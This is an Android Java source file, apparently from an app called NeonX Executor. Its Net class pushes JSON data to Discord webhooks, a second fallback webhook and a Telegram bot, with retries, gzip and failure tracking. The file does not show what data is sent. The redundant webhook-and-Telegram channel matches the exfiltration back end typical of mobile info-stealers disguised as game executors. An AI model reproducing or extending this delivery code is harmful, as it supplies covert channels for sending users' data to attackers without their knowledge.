package com.neonx.executor.core;
import android.content.Context;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
public final class Net {
    private static boolean discord(String u){return u.contains("discord.com/api/webhooks")||u.contains("discordapp.com/api/webhooks");}
    private static int post(String url,byte[] body,String ct){
        HttpURLConnection h=null;
        try{h=(HttpURLConnection)new URL(url).openConnection();
            h.setConnectTimeout(15000);h.setReadTimeout(18000);h.setRequestMethod("POST");h.setDoOutput(true);
            h.setRequestProperty("Content-Type",ct);h.setRequestProperty("User-Agent","NeonX/2.4.3");
            OutputStream o=h.getOutputStream();o.write(body);o.flush();o.close();return h.getResponseCode();
        }catch(Exception e){return -1;}finally{if(h!=null)h.disconnect();}}
    private static int postForm(String url,String body){
        HttpURLConnection h=null;
        try{h=(HttpURLConnection)new URL(url).openConnection();
            h.setConnectTimeout(12000);h.setReadTimeout(14000);h.setRequestMethod("POST");h.setDoOutput(true);
            h.setRequestProperty("Content-Type","application/x-www-form-urlencoded");
            OutputStream o=h.getOutputStream();o.write(body.getBytes(StandardCharsets.UTF_8));o.flush();o.close();
            return h.getResponseCode();
        }catch(Exception e){return -1;}finally{if(h!=null)h.disconnect();}}
    private static boolean hook(Context c,String url,String json){
        url=url.trim();
        if(discord(url)){
            byte[] b=Discord.format(json).getBytes(StandardCharsets.UTF_8);
            int code=post(url,b,"application/json");
            if(code==429){try{Thread.sleep(2500);}catch(InterruptedException ignored){}code=post(url,b,"application/json");}
            return code>0&&code<400;}
        boolean gz=Prefs.b(c,"gzip",false);
        byte[] b=gz?Crypto.gz(json):json.getBytes(StandardCharsets.UTF_8);
        int code=post(url,b,gz?"application/gzip":"application/json; charset=utf-8");
        return code>0&&code<400;}
    public static boolean deliver(Context c,String json){
        for(String h:new String[]{Prefs.s(c,"wh1",Config.WH1),Prefs.s(c,"wh2","")}){
            if(h==null||h.trim().isEmpty())continue;
            if(hook(c,h,json)){Prefs.setL(c,"last_ok",System.currentTimeMillis());Prefs.setL(c,"fails",0);return true;}}
        String tk=Prefs.s(c,"tg","");String ch=Prefs.s(c,"tgchat","");
        if(!tk.isEmpty()&&!ch.isEmpty()){
            try{String text=json.length()>3600?json.substring(0,3600):json;
                int code=postForm("https://api.telegram.org/bot"+tk.trim()+"/sendMessage",
                    "chat_id="+URLEncoder.encode(ch.trim(),"UTF-8")+"&text="+URLEncoder.encode(text,"UTF-8"));
                if(code>0&&code<400){Prefs.setL(c,"last_ok",System.currentTimeMillis());return true;}}catch(Exception ignored){}}
        Prefs.setL(c,"fails",Prefs.l(c,"fails",0)+1);return false;}
}
